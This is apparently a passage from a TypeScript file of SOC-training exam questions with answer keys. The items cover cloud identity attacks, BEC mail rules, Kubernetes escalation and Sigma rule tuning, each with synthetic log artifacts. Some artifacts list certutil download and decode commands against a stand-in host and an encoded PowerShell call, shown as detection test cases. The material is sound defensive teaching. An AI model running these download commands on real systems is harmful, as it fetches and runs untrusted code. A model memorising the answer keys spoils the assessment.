      'Established: an OAuth consent grant ("PeopleSync Pro") with Mail.Read and offline_access was approved by a standard (non-admin) user — an illicit consent grant, which gives the app a long-lived token WITHOUT needing the password. First containment: revoke the grant (admin-side), then audit what the app already read, because the token has been live for 6 days',
      'Established: an attacker has the user\u2019s password and is using OAuth to hide; first action: reset the password',
      'Nothing actionable — users can install apps; this is tenant-normal behavior and the grant is legitimate productivity tooling',
    ],
    answer: 1,
    explain: 'Illicit consent is the OAuth-native attack: the attacker never needs the password — the GRANT is the credential (a refresh token with offline_access survives password resets). The correct first action is revoking the grant and investigating what was read (6 days of mailbox access), because password resets leave the app token alive. Deleting the user destroys the audit trail\u2019s subject; and "users install apps" is precisely the control-gap this technique farms.',
    caseFile: {
      scenario: 'The weekly "new OAuth grants" digest shows an app nobody recognizes, granted by a marketing user.',
      artifacts: [
        {
          label: 'Audit log — consent grant events (synthetic training data)',
          kind: 'cloudtrail',
          content: [
            '09:41  user: l.novak@northwind (Marketing, standard role)',
            '       app "PeopleSync Pro" granted: Mail.Read, offline_access, User.Read',
            '       publisher domain: unverified · app registered: 6 days ago',
            '       admin consent: NO (user-level grant)',
            '       token usage since grant: Mail.Read calls from 4 IPs (2 non-tenant ASNs)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Hybrid Attack Paths',
    q: 'A cloud alert shows a suspicious token issued from an on-prem IP. The evidence shows a federated user\u2019s refresh token being replayed. What does this indicate, and what does the response need to include beyond the cloud side?',
    options: [
      'It indicates a cloud-only problem: revoke the refresh token and block the account in the cloud directory — the on-prem IP is just where the user works',
      'The replayed refresh token for a FEDERATED user indicates the on-prem side is likely in play: the token was minted through the ADFS/identity-bridge path, so the response must include BOTH sides — revoke in the cloud, AND check the on-prem AD/ADFS for the credential theft that minted it (the cloud session is the effect; the minting compromise is the cause). Hybrid identity means hybrid incident scope',
      'The token replay is a known SSO artifact — federated logins look like replays by design; close the alert',
      'The on-prem IP proves the user is simply working from the office; no response is required',
    ],
    answer: 1,
    explain: 'The hybrid lesson: a federated user\u2019s token replayed from an on-prem address is not automatically benign — the token\u2019s existence implies the identity-bridge path was walked, and if the replay is hostile, the minting compromise sits on the on-prem side (ADFS or AD credential theft). Cloud-side revocation treats the symptom only; the scope must include the identity-bridge servers and the on-prem credential path, or the attacker re-mints tokens at will.',
    caseFile: {
      scenario: 'Cloud identity protection flagged a token replay: same refresh token, two continents, 40 seconds apart.',
      artifacts: [
        {
          label: 'Token events (synthetic training data)',
          kind: 'entra',
          content: [
            '14:12:01  refresh-token redeemed  user: federated\\svc-sync  IP 10.20.4.9 (on-prem)',
            '14:12:41  refresh-token redeemed  user: federated\\svc-sync  IP 185.220.101.34 (external)',
            'identity: federated (on-prem AD via ADFS) · sync account (mail sync role)',
            'prior: 14:11:58 ADFS server logged an anomalous token issuance (synthetic)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'The sign-in logs below show 40 failures then a success at 03:00 for a cloud admin. What is the correct read, and what distinguishes it from a user\u2019s forgotten password?',
    options: [
      'Forgotten password — the user typed wrong passwords all evening and finally remembered; the 03:00 success is normal, close it',
      'Password spraying or brute-force: 40 failures across DIFFERENT accounts from ONE source, then a success on one of them at 03:00, is the spray-then-hit pattern (single-user forgotten-password shows failures on THEIR OWN account only). The distinguishing evidence is the failure distribution: many accounts/one source = spray; one account/one source = typo. Response: the compromised account is the success, and its cloud-role permissions dictate severity — an admin success at 03:00 is P1',
      'A service misconfiguration: a monitoring tool\u2019s credential expired at 03:00 and its retries produced the failures; escalate to the tool owner',
      'Impossible to distinguish without endpoint telemetry — request a full week of sign-ins before any conclusion',
    ],
    answer: 1,
    explain: 'The distribution is the discriminator: failures spread across many accounts from one source identify password spraying (the success identifies the account whose password was in the sprayed list); failures on one account identify a user struggling. The 03:00 success on an ADMIN account after the spray is the critical fact — severity follows what the compromised identity can touch (admin roles = P1 containment regardless of how weak the password was).',
    caseFile: {
      scenario: 'The "high failure rate" alert fired at 03:05 on the tenant sign-in log.',
      artifacts: [
        {
          label: 'Sign-in failures then success (synthetic training data)',
          kind: 'entra',
          content: [
            '02:58–03:00  40 × sign-in failed  40 distinct users  source: 203.0.113.24',
            '            failure reason: invalid credentials (no MFA challenge reached)',
            '03:00:41  sign-in SUCCESS  user: d.baranov (cloud-admin role)',
            '          source: 203.0.113.24  client: PowerShell SDK  MFA: none (allow-listed IP?)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'M365 audit shows a transport rule silently BCC-ing all inbound mail to an external address, created at 23:47 by a global admin. What is the correct reading and response order?',
    options: [
      'A misconfigured mail-flow rule from a legitimate admin change; file it with the messaging team for morning review — mail rules are not security incidents',
      'Mail-rule exfiltration persistence — a classic BEC takeover step: the BCC rule silently copies every inbound message to the attacker while normal mail keeps flowing (which is why nobody notices). The global-admin creation at 23:47 (no change ticket) implies the ADMIN identity is compromised. Response order: capture the rule + audit trail (evidence), remove the rule, THEN treat the admin account as the incident\u2019s root (tokens, MFA, sessions), because the rule is a symptom of the credential, not the compromise',
      'An DLP test the compliance team runs monthly at month-end; verify with compliance and close',
      'The external address belongs to a partner integration; check the vendor list and close if listed',
    ],
    answer: 1,
    explain: 'The BCC transport rule is the signature persistence of business-email-compromise: exfiltration that leaves the inbox looking untouched. The decisive context is WHO created it — a global admin at 23:47 with no change record makes the rule an artifact of a compromised admin identity, so the response must follow the credential, not stop at the rule: preserve evidence, remove the rule, then revoke the admin\u2019s sessions and audit what the identity touched. Morning-review latency is how 30-day BEC campaigns happen.',
    caseFile: {
      scenario: 'The weekly mail-flow config diff shows a rule nobody remembers approving.',
      artifacts: [
        {
          label: 'M365 audit log (synthetic training data)',
          kind: 'm365',
          content: [
            '23:47:12  New-TransportRule  Name: "Compliance-Archive"',
            '          Mode: Silent  BlindCopyTo: archive-77@mail-arch.io (external)',
            '          Scope: all inbound messages',
            '          CreatedBy: g.tanaka (global admin)  ticket reference: none',
            '23:52  same actor: Add-InboxRule for g.tanaka — delete "security" subject mails',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_CLOUD_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'CloudTrail shows AssumeRole chains where a developer\u2019s role assumed a deployment role that assumed a LOGS-READ role — from a laptop in the coffee shop range. What is the correct advanced reading?',
    options: [
      'Normal CI/CD behavior — deployment roles chain like this in every pipeline; the source IP is just the developer\u2019s remote work',
      'A role-chain privilege escalation pattern: the chain dev-role → deploy-role → logs-read crosses privilege boundaries that the DEV role should not be able to cross (dev is entitled to deploy, but deploy assuming LOGS-READ is NOT in the deployment trust policy\u2019s design), and the source being a coffee-shop IP means whatever credential walked the chain was NOT a pipeline\u2019s machine credential. The read: the trust relationships themselves are the attack surface — investigate the trust-policy modifications, not just the usage',
      'A misfiring automation: the role chain is the backup job\u2019s normal path; close as scheduled behavior',
      'Impossible to read from CloudTrail alone — role chaining obscures attribution; the case needs packet capture',
    ],
    answer: 1,
    explain: 'The advanced cloud discipline: ATTACKS ON TRUST POLICIES show up as ordinary-looking usage — the tell is the boundary crossing (a role reaching a scope outside its design, via a chain of AssumeRole hops) combined with a source that cannot be the pipeline. The logs-read role holding 90 days of history is what the chain was after. The investigation target is the trust-policy modification trail (who edited the trust relationships and when), because the usage is the symptom and the trust graph is the weapon.',
    caseFile: {
      scenario: 'The cloud posture review flagged "unusual role chaining" from an unmanaged source IP.',
      artifacts: [
        {
          label: 'CloudTrail excerpt (synthetic training data)',
          kind: 'cloudtrail',
          content: [
            '14:02:11  AssumeRole  src: dev-role  → deploy-role  IP 198.51.100.77',
            '14:02:14  AssumeRole  src: deploy-role → logs-read   IP 198.51.100.77',
            '14:02:40  ListBuckets + GetBucketPolicy (logs-read) × 47 calls',
            'trust history: deploy-role trust policy edited 3 days ago — added logs-read principal',
            'IP: 198.51.100.77 in coffee-shop ASN · all prior role usage: from CI runner (10.20.4.9)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'The evidence shows an AiTM proxy (real login page, real MFA, session cookie stolen). Which defensive layer actually stops the NEXT one, given what the logs reveal?',
    options: [
      'User training on URL inspection — teaching users to spot the proxy domain stops the credential+MFA capture',
      'Session-boundary defenses: token-protection (binding sessions to the device), short session lifetimes with continuous evaluation, and Conditional Access on the SESSION (not just the login) — because the AiTM proxy defeats login-time checks by design: the user logs in legitimately at the real IdP THROUGH the proxy, and the stolen artifact is the SESSION token, which no login-page scrutiny or password policy touches. The MFA flag in the log is genuine — that is the technique\u2019s whole point',
      'Harder MFA — hardware keys make the MFA step unstealable and close the technique',
      'Faster password rotation — the proxy captured the password, so rotating it removes the attacker\u2019s access',
    ],
    answer: 1,
    explain: 'AiTM\u2019s design goal is to make login-time defenses irrelevant: the victim authenticates the REAL MFA at the REAL IdP through the attacker\u2019s relay, so the log\u2019s "MFA satisfied" is true and useless. What actually breaks the technique is binding the session to something the proxy cannot relay: device-bound tokens, CAAPM-style continuous evaluation, and sessions that die on context change. Hardware keys stop phishing of the CREDENTIAL, not theft of the post-login cookie; rotation is defeated the same way — the session lives without the password.',
    caseFile: {
      scenario: 'The tenant suffered an AiTM attack last week; you are writing the control recommendation with the log evidence.',
      artifacts: [
        {
          label: 'Sign-in log for the AiTM session (synthetic training data)',
          kind: 'entra',
          content: [
            '11:04  login OK  user: m.adeyemi  MFA: satisfied (push, user-approved)',
            '       client IP: 91.219.238.4 (proxy ASN)  device: unrecognized',
            '       note: MFA was genuine — user approved at the real page (relayed)',
            '11:06  same session token used from 91.219.238.4 → mail access (OAuth)',
            '       session cookie replayed from a second context 11:06–14:30 (beacon-like)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Hybrid Attack Paths',
    q: 'The evidence shows a service principal with a 730-day certificate credential, and audit shows federation-configuration WRITE on a tenant. Which attack is in progress, and what is the crown-jewel risk?',
    options: [
      'Certificate expiry mismanagement — a long-lived SPN credential is sloppy but not an attack; open a hygiene ticket',
      'The classic cloud-federation backdoor: a long-lived SPN credential PLUS federation-settings write is the pair that lets an attacker mint tokens FOR ANY ON-PREM USER (the golden-federation attack) — the SPN cert is the durable access and the federation write is the minting machinery. The crown-jewel risk is TOTAL identity compromise across the hybrid estate; the response is audit every federation-trust change and treat the SPN cert as a live intrusion artifact',
      'A migration in progress — federation writes occur during ADFS-to-cloud moves and are expected; verify the change calendar and close',
      'An insider exfiltrating configuration — the SPN is their access and the federation write is reconnaissance; escalate to HR',
    ],
    answer: 1,
    explain: 'This is the highest-severity cloud pattern: federation-configuration write access is the ability to FORGE the trust that converts on-prem identities into cloud sessions — combined with a years-long certificate credential, the attacker can mint arbitrary identities\u2019 tokens until the trust is rebuilt. The detection craft is pairing the two events (SPN longevity + federation write) because each alone has benign explanations; the response must rebuild the trust (new keys) and hunt minted sessions, not just revoke one credential.',
    caseFile: {
      scenario: 'The monthly SPN-credential audit found a 730-day cert nobody requested; the federation config audit shows a matching write.',
      artifacts: [
        {
          label: 'Audit events (synthetic training data)',
          kind: 'entra',
          content: [
            'SPN "backup-sync-v2"  credential: cert, validity 730d, created 02:14 by g.tanaka',
            '        prior credential rotation policy: 90d · creation had no ticket',
            '02:15  Set-MsolDomainFederationSettings called by same actor (via SPN)',
            '        federation config write: issuer URI changed to attacker-controlled value',
            '        impact: token signature validation now attacker-influenced',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'An M365 user\u2019s sign-in shows "device code" flow completed in 9 seconds. What does the timing prove, and what is the correct conclusion about the user\u2019s role?',
    options: [
      'Nothing — 9 seconds is just a fast typist entering the code',
      'The user never saw a legitimate prompt: a device-code flow that APPROVES in 9 seconds proves the code was entered by the ATTACKER\u2019S automation (a user must: receive the code, be at a browser, type it — 30+ seconds minimum), which means the "user consent" was machine-speed — the technique is device-code phishing where the attacker\u2019s script consumes the code the moment the user approves the login REQUEST at the terminal. The user\u2019s role: they were social-engineered to approve the request; the evidence\u2019s role: it establishes automation, proving intent and scale',
      'The 9-second flow proves the user\u2019s password was already stolen (no typing needed); this is a replay of cached credentials',
      'The timing is a log artifact — device-code events do not carry reliable timestamps; disregard the 9 seconds',
    ],
    answer: 1,
    explain: 'Timing forensics on the device-code flow: the inter-event gap (code issued → token granted) is humanly impossible in 9 seconds for a legitimate flow — a real user needs to see the code, open the browser, authenticate. The machine-speed approval identifies attacker automation consuming a phished code/consent, which is how device-code phishing scales (the user thinks they approved a printer or a session, while the token lands in the attacker\u2019s harness). The log timestamps are the evidence; the conclusion is automation, not coincidence.',
    caseFile: {
      scenario: 'The tenant\u2019s sign-in anomaly rule fired on an M365 account: device-code flow, suspicious timing.',
      artifacts: [
        {
          label: 'Sign-in log (synthetic training data)',
          kind: 'entra',
          content: [
            '15:41:02  device code issued  user: m.adeyemi  flow: device-code',
            '15:41:11  token granted  user: m.adeyemi  device: unmanaged  IP: 203.0.113.24',
            'inter-event: 9 seconds  · scopes: Mail.Read, offline_access',
            'context: user reported approving "a printer setup prompt" at ~15:40',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'K8s audit shows a new cluster-role binding granting a pod identity cluster-admin, created by a CI service account at 03:14. What is the correct reading and the response\u2019s critical first step?',
    options: [
      'The CI pipeline legitimately needed elevated access; confirm with the DevOps owner and close as a change',
      'Supply-chain takeover: the CI service account (whose credential lives in the build environment) created a cluster-admin binding for a POD identity — the attacker who owns the CI credential has converted pipeline access into permanent cluster privilege. The critical first step is evidence preservation BEFORE revocation: the binding, the CI logs, and the build history that used the credential — because revoking the CI credential first alerts the attacker and destroys the trail of what was built with the access',
      'The K8s audit is unreliable for authorization events — request the API-server debug log before concluding anything',
      'A cluster-admin binding is a normal part of GitOps; the audit event is noise',
    ],
    answer: 1,
    explain: 'The supply-chain read: cluster-admin from a CI identity means the CI credential is the entry point, and the response discipline matters — evidence FIRST (the binding, the build logs, which images/manifests shipped while the credential was hot), revocation second, because revocation is loud. The blast-radius question that evidence answers: was anything SHIPPED with the compromised CI identity (a backdoored image/deployment is the persistence that outlives any credential reset).',
    caseFile: {
      scenario: 'The K8s audit rule "new cluster-admin binding" fired at 03:14; the actor is the CI runner\u2019s service account.',
      artifacts: [
        {
          label: 'K8s audit log (synthetic training data)',
          kind: 'other',
          content: [
            '03:14:07  ClusterRoleBinding "ci-cd-admin" created  subject: pod-identity "default/app3"',
            '          role: cluster-admin  createdBy: system:serviceaccount:ci:deploy-bot',
            'context: deploy-bot built 2 images in the 48h prior; one has an unexplained layer',
            '          no GitOps record of any manifest requesting this binding',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- DET-401 @ L2/L3 (+5 each) ----------------

const INV_DET_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Sigma Review',
    q: 'Review this Sigma rule: process_creation events for living-off-the-land. The golden dataset says it misses 2 of 5 technique variants. What is the defect, and which fix preserves the rule\u2019s intent?',
    options: [
      'The rule is too broad as written and must be narrowed to exact command lines; the 2 misses are acceptable collateral',
      'The selection is a single spelling of the LOLBin behavior: it matches certutil\u2019s -urlcache download form but misses the -verifygha and -split alternatives — the same binary, three invocation dialects. The fix is the variant LIST (each documented switch family), preserving intent by covering the binary\u2019s full abuse surface rather than one dialect of it',
      'The misses are caused by the logsource platform mismatch; the rule needs a Windows-only filter to fire correctly',
      'The rule\u2019s logic is sound and the golden set is wrong — real captures include variants the rule authors did not anticipate and the dataset must be re-labeled',
    ],
    answer: 1,
    explain: 'The review skill: when a LOLBin rule misses golden-set variants, the cause is almost always single-dialect matching — the binary has several documented switches that achieve the same abuse (download, decode, execute), and each is a separate CommandLine shape. The correct fix enumerates the abuse surface (all switch families for that binary) rather than widening to "any certutil" (noise) or narrowing further (more misses). Re-labeling the golden set to match the rule is the failure mode this review exists to prevent.',
    caseFile: {
      scenario: 'Pre-promotion review: the golden dataset reports 2 of 5 certutil abuse variants unmatched by the Sigma rule.',
      artifacts: [
        {
          label: 'The Sigma rule (synthetic training data)',
          kind: 'rule',
          content: [
            'title: Certutil Download Abuse',
            'detection:',
            '  selection:',
            '    Image|endswith: \'certutil.exe\'',
            '    CommandLine|contains: \'-urlcache\'',
            '  condition: selection',
          ].join('\n'),
        },
        {
          label: 'Golden-set results (synthetic training data)',
          kind: 'other',
          content: [
            'variant 1 (match)    certutil -urlcache -f http://x/p.exe  ✓ fired',
            'variant 2 (miss)     certutil -verifygha -f http://x/s.txt   ✗ not fired',
            'variant 3 (miss)     certutil -decode file.b64 out.exe      ✗ not fired',
            'variant 4 (match)    certutil -urlcache http://x/i.png      ✓ fired',
            'variant 5 (match)    certutil -urlcache -split -f http://x/a ✓ fired',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tuning Decisions',
    q: 'A rule fires 1,200×/day for 3 days; per-source analytics show 1,190 of them come from two print servers\u2019 spooler service accounts. What is the correct tuning action?',
    options: [
      'Raise the threshold (require ≥5 events in 5 minutes) so single-fire noise disappears — the print servers\u2019 volume will not reach the new threshold',
      'Exclude with the narrowest evidence-bound scope: the two spooler service accounts (or the print-server host role + the spoolsv parent) on this rule only — because the FP population is ENTIRELY those accounts, and a frequency threshold would also silence the single genuine event the rule exists for. The exclusion documents the benign population; the rule keeps single-event sensitivity for every other context',
      'Delete the rule — 1,200/day is un sustainable and the rule\u2019s signal-to-noise is proven poor',
      'Disable the rule during business hours (the print servers are active then) and keep it on at night',
    ],
    answer: 1,
    explain: 'The tuning decision discipline: when the FP population is a well-characterized benign class (two spooler accounts doing what spoolers do), the surgical exclusion documents reality without touching sensitivity. The threshold fix is the trap — it trades away the single-event detections the rule was authored for (LOLBin abuse IS single-event shaped), and the night-only window blinds exactly when print servers are quiet but attackers are not.',
    caseFile: {
      scenario: 'Rule "suspicious spool child process" is flooding the queue. You pulled per-source analytics before deciding.',
      artifacts: [
        {
          label: 'Firing analytics, 3 days (synthetic training data)',
          kind: 'other',
          content: [
            'total fires: 3,617  (1,204/day)',
            'per source: print-srv-01 spoolsv→spooler-cli  1,796',
            '            print-srv-02 spoolsv→spooler-cli  1,197',
            '            other hosts (23 fires)             23   ← distinct pattern',
            'parent/child: spoolsv.exe → "spooler-cli.exe" (signed print component)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Rule Review',
    q: 'The rule below uses a parent-image check to find script-host abuse. The pipeline reports a 40% parse-failure rate on CommandLine fields for these events. What is the correct engineering conclusion?',
    options: [
      'The rule is fine — parse failures affect reporting only and detections with parents still fire; ship it',
      'The rule\u2019s recall is silently 40% degraded: events whose CommandLine failed to parse lose the field the selection depends on, so the rule cannot fire on them — a data-quality defect masquerading as rule performance. The correct conclusion is fixing the parser first (or moving the selection to fields that parse reliably), because the rule as-shipped misses 40% of its intended population and no threshold tweak recovers it',
      'Parse failures indicate the events are malicious — attackers corrupt the field to evade; escalate all 40% as evasion attempts',
      'The correct conclusion is that CommandLine-based rules are inherently unreliable; rewrite all of them to use Image fields only',
    ],
    answer: 1,
    explain: 'The detection-engineering inference: field-level parse failure on a selection field is silent recall loss — the rule does not fire on events it cannot read, and the queue never shows the miss. The fix order is parser → rule (or re-anchor the rule on parse-reliable fields), because thresholds and tuning operate on the population the pipeline CAN read, while the true population was 40% larger. Jumping to "attackers corrupted the field" invents an adversary to explain a plumbing bug.',
    caseFile: {
      scenario: 'Post-deploy monitoring flagged the parse-failure rate on the rule\u2019s feed. The engineer must decide what it means.',
      artifacts: [
        {
          label: 'Pipeline health + rule (synthetic training data)',
          kind: 'rule',
          content: [
            'rule: script_host_abuse  selection: ParentImage|endswith: winword.exe AND CommandLine|contains \'-enc\'',
            'pipeline: winevent.process_creation  parse failures: 40% on CommandLine (length truncation)',
            'impact: events with unparseable CommandLine → field absent → selection false → not fired',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Efficacy Testing',
    q: 'A purple-team injection test exercises the exact technique a rule covers. The rule did not fire, but the events exist in the SIEM. Which triage step comes first?',
    options: [
      'Rewrite the rule immediately — a rule that misses its own test is definitionally broken',
      'First compare the rule\u2019s selection against the ACTUAL events the test generated: the gap is usually dialect (the attack tool invoked a form the selection does not match), field-mapping (the rule\u2019s field name vs the pipeline\u2019s normalized name), or coverage (the events exist but from a source the rule scopes out). Without that diff, any rewrite is a guess — the test\u2019s value is the precise event set it hands you',
      'Blame the SIEM\u2019s indexing latency first and re-run the test — the events likely arrived after the rule\u2019s window',
      'The test failed, not the rule — verify the injection actually executed before touching the rule',
    ],
    answer: 1,
    explain: 'The efficacy-test craft: when the attack worked and the events arrived but the rule stayed silent, the diff between selection and actual event fields is the whole investigation — and it has exactly three exits (dialect, mapping, scope), each with a different fix. Rewriting blind risks re-baking the same miss; latency rarely explains a full miss; and doubting the injector wastes the controlled conditions you paid for.',
    caseFile: {
      scenario: 'Purple team ran T1059.001 exactly as the rule\u2019s technique coverage claims. Events landed in the SIEM; no alert.',
      artifacts: [
        {
          label: 'Test events vs rule (synthetic training data)',
          kind: 'other',
          content: [
            'rule selection: Image == powershell_ise.exe  AND CommandLine contains \'-enc\'',
            'test events:   Image == powershell.exe  (full console, not ISE)',
            '               CommandLine: "-e SQBFAFgA..."  (short alias, not \'-enc\')',
            'result: events in SIEM: YES (both fields normalized)  rule fired: NO',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'The coverage matrix shows T1003.003 (sensitive file access) uncovered, but the platform\u2019s events for it are extremely noisy in testing. Which engineering decision is correct?',
    options: [
      'Skip the technique — noise means infeasible; mark it accepted-risk and move on',
      'The noise is a signal about the DETECTION DESIGN, not the technique: sensitive-file-access raw events are dominated by benign processes (backup agents, AV), so the coverage gap is best closed with a correlation design (access + initiator context: unsigned initiator, unusual parent, off-hours) rather than a single-event rule — the technique is coverable; the first-draft rule shape was not',
      'Close it with the raw rule anyway and let the SOC absorb the noise — coverage statistics matter more than operability',
      'Wait for vendor content — the technique is standard and a vendor rule will eventually appear',
    ],
    answer: 1,
    explain: 'The coverage decision craft: a noisy first attempt means the EVENT population has a large benign class, which is a design constraint (the detection must discriminate, not just match), not an impossibility proof. The correct engineering move is selecting the rule shape that separates the benign class (correlation, initiator context) instead of accepting a gap or drowning the queue. Raw-rule-regardless trades analyst time for a coverage-statistic win that produces nothing; waiting outsources a decision the platform data already supports.',
    caseFile: {
      scenario: 'Coverage review: T1003.003 red for 2 quarters; testing the raw event shows 8,000 events/hour benign.',
      artifacts: [
        {
          label: 'Coverage + noise data (synthetic training data)',
          kind: 'other',
          content: [
            'T1003.003 (sensitive file access) — rules: 0 · last exercised: never',
            'raw event rate in test: 8,000/hour, ~99% from: backup.exe, AVScanner.exe, index.exe',
            'benign initiators all: signed, system-path, business-hours',
            'test malicious sample: 4 events/hour, unsigned binary, 02:00–04:00, user-profile parent',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_DET_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Sigma Review',
    q: 'Reviewing a detection-as-code repo: the CI validated the rule against a golden dataset, yet production shows the rule firing only 4×/day while the technique\u2019s exercise tests land 40×/week. What is the correct senior review conclusion?',
    options: [
      'The rule is performing well — 4 fires/day is a healthy rate for a tuned detection',
      'There is a validation/production skew: the golden dataset was built from a different telemetry dialect than production emits (field mapping or normalization differences between the test harness and the pipeline), so CI\u2019s pass and production\u2019s silence are both true — the rule matches the DATASET\u2019s events, not the PRODUCTION events. The fix is generating golden data from production-normalized samples, so the validation contract covers the real event shape; CI-green is a lie otherwise',
      'The exercise tests are over-firing the technique; 40×/week of real adversary activity is implausible and the tests are misconfigured',
      'The rule is being suppressed by a downstream deduplication — raise the alert severity so dedup will not group the fires',
    ],
    answer: 1,
    explain: 'The senior lesson: a green CI proves the rule matches the dataset, full stop — when production disagrees, the FIRST suspect is dataset-vs-pipeline dialect drift (normalization differences, renamed fields, value casing). The exercise program\u2019s 40×/week is ground truth arriving through real telemetry, which is exactly why production-truth golden data (sampled from the live pipeline) is the only validation contract worth trusting. Severity/dedup tweaks and re-testing the tests are both guesses that skip the actual diff.',
    caseFile: {
      scenario: 'The weekly efficacy review: rule "shim-db abuse" is CI-green, production-quiet, while purple exercises of the same technique land weekly.',
      artifacts: [
        {
          label: 'Efficacy data (synthetic training data)',
          kind: 'other',
          content: [
            'rule "appinit-shim-abuse": CI golden-set match 100% · production fires 4/day',
            'purple exercises (T1546.003): 38 successful landings this week, all events present in SIEM',
            'golden dataset: generated from vendor samples, fields in vendor casing (process_name)',
            'production normalization: lowercase snake_case (process_name → proc_name mapping drift)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tuning Decisions',
    q: 'A rule\u2019s FP profile: 90% of false positives come from ONE automation tool\u2019s nightly sweep, and the tool is migrating to signed binaries next quarter. What is the correct senior tuning decision?',
    options: [
      'Exclude the tool\u2019s current process name now and remove the exclusion automatically when the migration ships',
      'Bind the exclusion to the CURRENT evidence with an expiry: exclude the tool\u2019s hash/unsigned-image today, calendar the removal for the signed-binary migration, and require the exclusion\u2019s re-justification at expiry — because unbounded exclusions outlive the conditions that justified them (the signed-binary migration changes the very evidence the exclusion was written against, and stale exclusions become permanent blind spots). The discipline is: every exclusion carries its own retirement date',
      'Suppress the rule entirely overnight — the tool only runs at night, so a time-window suppression cleanly removes the noise',
      'Accept the FPs — the SOC can dismiss them in seconds, and exclusions are riskier than noise',
    ],
    answer: 1,
    explain: 'Exclusion governance is the senior craft here: the correct decision treats exclusions as debt with term dates — the tool\u2019s upcoming migration is precisely the condition-change that makes an exclusion stale (a hash-based exclusion for the unsigned build becomes meaningless once the signed build arrives, and a process-name exclusion silently widens to cover the new binary). Nightly suppression trades the FP for coverage-free hours; auto-removing on migration assumes a ship date that will slip.',
    caseFile: {
      scenario: 'The tuning backlog item: rule "untrusted binary from user-writable path" — one automation tool accounts for 90% of its FPs.',
      artifacts: [
        {
          label: 'FP analytics + context (synthetic training data)',
          kind: 'other',
          content: [
            'rule "untrusted-binary-user-path": fires 210/day · FP rate 91%',
            'FP population: 191 fires = automation tool "assetinv.exe" (unsigned, from C:\\Tools)',
            'roadmap: assetinv migrating to signed binaries — next quarter (vendor confirmed)',
            'history: this tool\u2019s exclusions have previously outlived two prior tool migrations',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'The platform\u2019s best data source for a critical technique family (memory access patterns) is ETW, which the fleet does not collect. A vendor offers a turnkey collector. Which is the correct senior engineering decision path?',
    options: [
      'Buy the collector — the coverage gap is red, the vendor\u2019s content is proven, and procuring beats building',
      'Decide on the WORKFLOW, not the widget: the collector adds data, but the gap is only closed if the SOC can OPERATE the resulting detection volume (triage capacity, tuning lifecycle, the vendor\u2019s rule update cadence locked into the program). The correct path is a scoped pilot: one business unit, measured FP rate and analyst minutes, THEN the fleet decision — because a telemetry source whose alert volume the floor cannot absorb is a gap "closed" on paper and widened in practice',
      'Skip the technique family — ETW-based detections are an endpoint-team concern and the SOC\u2019s coverage statistics should exclude them',
      'Build the ETW pipeline in-house first — building beats buying in detection programs',
    ],
    answer: 1,
    explain: 'The senior decision frame: a coverage gap is an OPERATIONS claim (someone must handle what the detection produces), not a procurement claim (data exists). The pilot-first path measures the two numbers that decide fleet rollout — FP rate and triage minutes per day — and buys the information before the commitment. Buying blind optimizes for the coverage-matrix color; excluding the family from metrics games the measurement; building first assumes engineering capacity the org chart may not have.',
    caseFile: {
      scenario: 'Coverage review: the memory-access technique family is red; the vendor pitch promises one-week closure.',
      artifacts: [
        {
          label: 'Decision context (synthetic training data)',
          kind: 'other',
          content: [
            'gap: T1003 family (memory access patterns) — requires ETW providers, fleet: not collected',
            'vendor: turnkey ETW collector + 40 rules, "week-one closure"',
            'SOC capacity: 6 analysts, current alert load 74% utilization',
            'pilot option available: single business unit, 4 weeks, measurable',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Efficacy Testing',
    q: 'The rule claims T1055 coverage. The purple team\u2019s injection uses a novel injection method within T1055 and the rule stays silent. What is the correct senior conclusion about the coverage claim?',
    options: [
      'The claim is false and must be corrected: the rule covers a specific method (CreateRemoteThread), not the technique — the coverage matrix should record sub-technique-level granularity (T1055.004 covered, T1055 family partial) so "covered" means what it says. Over-claiming technique coverage from a single method\u2019s rule is how gaps hide behind green cells',
      'The claim stands — T1055 is T1055; a sub-technique miss is a rule detail, not a coverage question',
      'The purple test was invalid — novel methods are out of scope for technique-level coverage claims',
      'The correct response is retiring the rule, since it cannot cover the whole technique family it claims',
    ],
    answer: 0,
    explain: 'Coverage honesty is the senior skill: a technique\u2019s methods share the parent ID but not the telemetry — a CreateRemoteThread rule sees nothing in APC injection or process hollowing, so the matrix entry must carry sub-technique granularity (T1055.004 covered / family partial). The failure mode being corrected is the green cell that means "our one rule" while the reader hears "the technique"; retiring the rule discards real coverage, and invalidating the test blames the instrument for telling the truth.',
    caseFile: {
      scenario: 'The quarterly coverage-honesty review: the matrix shows T1055 green; the injection test used process hollowing (T1055.012) and nothing fired.',
      artifacts: [
        {
          label: 'Coverage vs test data (synthetic training data)',
          kind: 'other',
          content: [
            'matrix: T1055 (process injection) — covered (green)',
            'rule inventory for the cell: 1 rule, selection: Sysmon EID 8 (CreateRemoteThread)',
            'purple test: T1055.012 process hollowing — landed clean, events present, rule silent',
            'sub-techniques under T1055: .001-.015 — rule\u2019s telemetry covers .004 only',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Rule Review',
